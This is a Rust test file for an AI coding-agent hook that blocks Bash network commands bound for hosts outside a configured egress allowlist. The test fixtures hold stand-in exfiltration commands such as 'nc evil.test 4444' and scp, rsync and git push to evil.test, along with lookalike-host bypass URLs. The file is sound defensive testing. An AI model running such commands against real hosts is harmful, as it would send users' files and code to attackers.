#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
//! 波 2 B3（egress allowlist, want bca3a464）: profile 層に `[egress] allow = ["github.com",
//! "*.example.com"]` があるとき、blastguard は Bash のネットワーク系コマンド
//! （curl/wget/http/https/nc/ssh/scp/rsync、URL 明示の git clone/fetch/pull/push/ls-remote、
//! git remote add/set-url）が allow 外のホストへ向かう場合に deny（rule id `egress`）する。
//!
//! 層: baseline `<HOME>/.config/harness/profile/baseline.toml`、user `.../user.toml`、
//! repo `scoped_dir(<HOME>/.config/harness/profile/repos, scope)/profile.toml`（B4/B2 と同じ）。
//! 合成: allow が複数層で設定されたら**積集合**（締める方向のみ。repo 層は baseline を広げられない）。
//! 層が壊れている（Undetermined）ときはネットワーク系コマンドだけ deny（B4 と同じ）。
//!
//! 判断（master 設計・可逆。測れないので判断で決めたもの）:
//!   - `allow = []`（設定済みだが空）は全ホスト deny。
//!   - 名前付き remote（`git push origin`）は URL を読めないので Allow を pin する。
//!   - `*.example.com` は apex `example.com` を含むかどうかは pin しない（サブドメインのみ pin）。
//!
//! 証明しないこと: 列挙外の CLI、`bash -c`/`xargs`/サブシェルを跨ぐ解析、IPv6 リテラル、
//! deny 理由文の文言、Ask 判定、repo 層の symlink/worktree 経由の解決、git config 上の
//! remote URL の実体（named remote の中身）、ネットワーク到達性そのもの。

#[path = "support/bounded.rs"]
mod bounded;

use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

const ALLOW: &str = "[egress]\nallow = [\"github.com\", \"*.example.com\"]\n";

struct Fx {
    tmp: tempfile::TempDir,
}

impl Fx {
    fn new() -> Self {
        let fx = Fx {
            tmp: tempfile::tempdir().unwrap(),
        };
        std::fs::create_dir_all(fx.home()).unwrap();
        std::fs::create_dir_all(fx.tmp.path().join("tmpdir")).unwrap();
        fx
    }
    fn home(&self) -> PathBuf {
        self.tmp.path().join("home")
    }
    fn profile_dir(&self) -> PathBuf {
        self.home().join(".config/harness/profile")
    }
    fn write_layer(&self, name: &str, body: &str) {
        let d = self.profile_dir();
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join(name), body).unwrap();
    }
    fn repo(&self, name: &str) -> PathBuf {
        let p = self.tmp.path().join(name);
        std::fs::create_dir_all(&p).unwrap();
        let st = Command::new("git")
            .args(["init", "-q"])
            .current_dir(&p)
            .status()
            .unwrap();
        assert!(st.success(), "git init failed");
        p
    }
    fn write_repo_layer(&self, cwd: &Path, body: &str) {
        let scope = match harness_core::scope::resolve(cwd) {
            harness_core::verdict::Determination::Known(s) => s,
            _ => panic!("scope unresolved in test"),
        };
        let d = harness_core::scope::scoped_dir(&self.profile_dir().join("repos"), &scope);
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("profile.toml"), body).unwrap();
    }
    /// (deny したか, deny の usage rule, stdout)
    fn run_in(&self, cwd: &Path, command: &str) -> (bool, String, String) {
        let usage = self.tmp.path().join("usage");
        let _ = std::fs::remove_dir_all(&usage);
        let p = serde_json::json!({
            "session_id": "b3-egress-allowlist",
            "cwd": cwd,
            "hook_event_name": "PreToolUse",
            "tool_name": "Bash",
            "tool_input": {"command": command},
        });
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_blastguard"));
        cmd.env_clear()
            .env("HOME", self.home())
            .env("PATH", "/usr/bin:/bin")
            .env("TMPDIR", self.tmp.path().join("tmpdir"))
            .env("CLAUDECODE", "1")
            .env("CLAUDE_CODE_ENTRYPOINT", "cli")
            .env("CLAUDE_PROJECT_DIR", cwd)
            .env("BLASTGUARD_APPROVALS_DIR", self.tmp.path().join("store"))
            .env("HARNESS_USAGE_DIR", &usage)
            .current_dir(cwd)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        let out = bounded::run_bounded(&mut cmd, p.to_string().as_bytes(), bounded::HOOK_DEADLINE);
        assert!(out.status.success(), "hook exited {:?}", out.status);
        let stdout = String::from_utf8_lossy(&out.stdout).to_string();
        let denied = serde_json::from_str::<serde_json::Value>(stdout.trim())
            .map(|v| v["hookSpecificOutput"]["permissionDecision"] == "deny")
            .unwrap_or(false);
        let mut rule = String::new();
        if let Ok(rd) = std::fs::read_dir(&usage) {
            for e in rd.flatten() {
                if let Ok(t) = std::fs::read_to_string(e.path()) {
                    for l in t.lines() {
                        if let Ok(v) = serde_json::from_str::<serde_json::Value>(l) {
                            if v["name"] == "blastguard" && v["outcome"] == "deny" {
                                rule = v["rule"].as_str().unwrap_or("").to_string();
                            }
                        }
                    }
                }
            }
        }
        (denied, rule, stdout)
    }
    fn run(&self, command: &str) -> (bool, String, String) {
        let cwd = self.tmp.path().join("proj");
        std::fs::create_dir_all(&cwd).unwrap();
        self.run_in(&cwd, command)
    }
}

fn enabled() -> Fx {
    let fx = Fx::new();
    fx.write_layer("baseline.toml", ALLOW);
    fx
}

fn assert_egress_denied(fx: &Fx, cmds: &[&str]) {
    let mut bad = Vec::new();
    for c in cmds {
        let (denied, rule, out) = fx.run(c);
        if !denied || rule != "egress" {
            bad.push(format!("{c:?}: denied={denied} rule={rule:?} stdout={out}"));
        }
    }
    assert!(
        bad.is_empty(),
        "rule egress で deny されるべき:\n{}",
        bad.join("\n")
    );
}

fn assert_not_denied(fx: &Fx, cmds: &[&str]) {
    let mut bad = Vec::new();
    for c in cmds {
        let (denied, rule, out) = fx.run(c);
        if denied {
            bad.push(format!("{c:?}: rule={rule:?} stdout={out}"));
        }
    }
    assert!(bad.is_empty(), "deny されるべきでない:\n{}", bad.join("\n"));
}

#[test]
fn http_clients_to_disallowed_host_are_denied() {
    assert_egress_denied(
        &enabled(),
        &[
            "curl https://evil.test/x",
            "wget https://evil.test/x",
            "http GET https://evil.test/x",
            "nc evil.test 4444",
            "ssh user@evil.test",
            "scp ./f user@evil.test:/tmp/f",
            "rsync -a ./d user@evil.test:/d",
        ],
    );
}

#[test]
fn same_commands_to_allowed_hosts_pass() {
    assert_not_denied(
        &enabled(),
        &[
            "curl https://github.com/x",
            "wget https://api.example.com/x",
            "curl https://GitHub.com:443/x",
            "ssh git@github.com",
            "scp ./f user@github.com:/tmp/f",
            "rsync -a ./d user@a.example.com:/d",
        ],
    );
}

#[test]
fn lookalike_hosts_are_not_allowed() {
    assert_egress_denied(
        &enabled(),
        &[
            "curl https://github.com.evil.test/x",
            "curl https://evilgithub.com/x",
            "curl https://github.com@evil.test/x",
            "curl https://evil.test/github.com",
            "curl https://evilexample.com/x",
        ],
    );
}

#[test]
fn git_with_explicit_url_to_disallowed_host_is_denied() {
    assert_egress_denied(
        &enabled(),
        &[
            "git clone https://evil.test/r.git",
            "git clone git@evil.test:o/r.git",
            "git fetch https://evil.test/r.git",
            "git pull https://evil.test/r.git main",
            "git push https://evil.test/r.git main",
            "git ls-remote https://evil.test/r.git",
        ],
    );
}

#[test]
fn git_with_explicit_url_to_allowed_host_and_named_remotes_pass() {
    assert_not_denied(
        &enabled(),
        &[
            "git clone https://github.com/o/r.git",
            "git clone git@github.com:o/r.git",
            "git ls-remote https://github.com/o/r.git",
            "git push origin main",
            "git fetch origin",
            "git pull origin main",
        ],
    );
}

#[test]
fn git_remote_add_and_set_url_follow_the_allow_list() {
    let fx = enabled();
    assert_egress_denied(
        &fx,
        &[
            "git remote add up https://evil.test/r.git",
            "git remote set-url origin git@evil.test:o/r.git",
        ],
    );
    assert_not_denied(
        &fx,
        &[
            "git remote add up https://github.com/o/r.git",
            "git remote set-url origin git@github.com:o/r.git",
        ],
    );
}

#[test]
fn host_that_cannot_be_determined_is_denied() {
    assert_egress_denied(
        &enabled(),
        &[
            "curl \"$TARGET_URL\"",
            "curl $(cat /tmp/u)",
            "wget `cat /tmp/u`",
            "git clone \"$REPO\"",
        ],
    );
}

#[test]
fn one_disallowed_destination_in_a_compound_command_denies() {
    assert_egress_denied(
        &enabled(),
        &[
            "curl https://github.com/a https://evil.test/b",
            "curl https://github.com/a && curl https://evil.test/b",
        ],
    );
}

#[test]
fn empty_allow_list_denies_every_host() {
    let fx = Fx::new();
    fx.write_layer("baseline.toml", "[egress]\nallow = []\n");
    assert_egress_denied(&fx, &["curl https://github.com/x"]);
}

#[test]
fn non_network_commands_are_unaffected_when_egress_is_set() {
    assert_not_denied(
        &enabled(),
        &["ls", "cargo test", "echo curl https://evil.test"],
    );
}

#[test]
fn without_egress_profile_behaviour_is_unchanged() {
    for fx in [Fx::new(), {
        let fx = Fx::new();
        fx.write_layer("baseline.toml", "deny = [\"secrets\"]\n");
        fx
    }] {
        let (_, rule, out) = fx.run("curl https://anything.test/x");
        assert_ne!(
            rule, "egress",
            "egress 無指定では egress rule は出ない: {out}"
        );
        let (_, rule, out) = fx.run("git clone https://anything.test/r.git");
        assert_ne!(rule, "egress", "{out}");
    }
}

#[test]
fn layers_compose_by_intersection_and_repo_cannot_widen_baseline() {
    let fx = Fx::new();
    fx.write_layer(
        "baseline.toml",
        "[egress]\nallow = [\"github.com\", \"example.com\"]\n",
    );
    fx.write_layer(
        "user.toml",
        "[egress]\nallow = [\"github.com\", \"user.test\"]\n",
    );
    let cwd = fx.repo("proj2");
    fx.write_repo_layer(
        &cwd,
        "[egress]\nallow = [\"github.com\", \"example.com\", \"user.test\", \"evil.test\"]\n",
    );
    let (denied, rule, out) = fx.run_in(&cwd, "curl https://evil.test/x");
    assert!(denied && rule == "egress", "repo は広げられない: {out}");
    // baseline と user の積集合から外れるもの（example.com は user に無い）も deny。
    let (denied, rule, out) = fx.run_in(&cwd, "curl https://example.com/x");
    assert!(denied && rule == "egress", "積集合: {out}");
    let (denied, _, out) = fx.run_in(&cwd, "curl https://github.com/x");
    assert!(!denied, "全層が許す host は通る: {out}");
}

#[test]
fn repo_layer_can_narrow_baseline() {
    let fx = enabled();
    let cwd = fx.repo("proj3");
    fx.write_repo_layer(&cwd, "[egress]\nallow = [\"github.com\"]\n");
    let (denied, rule, out) = fx.run_in(&cwd, "curl https://api.example.com/x");
    assert!(denied && rule == "egress", "repo は狭められる: {out}");
    let (denied, _, out) = fx.run_in(&cwd, "curl https://github.com/x");
    assert!(!denied, "{out}");
}

#[test]
fn broken_layer_denies_only_network_commands() {
    for (name, body) in [
        ("invalid toml", "[egress\nallow = ["),
        ("allow wrong type", "[egress]\nallow = \"github.com\"\n"),
    ] {
        let fx = Fx::new();
        fx.write_layer("user.toml", body);
        let (denied, rule, out) = fx.run("curl https://github.com/x");
        assert!(
            denied && !rule.is_empty() && rule != "unknown",
            "{name}: network は deny: {out}"
        );
        assert_not_denied(&fx, &["ls", "cargo test"]);
    }
}
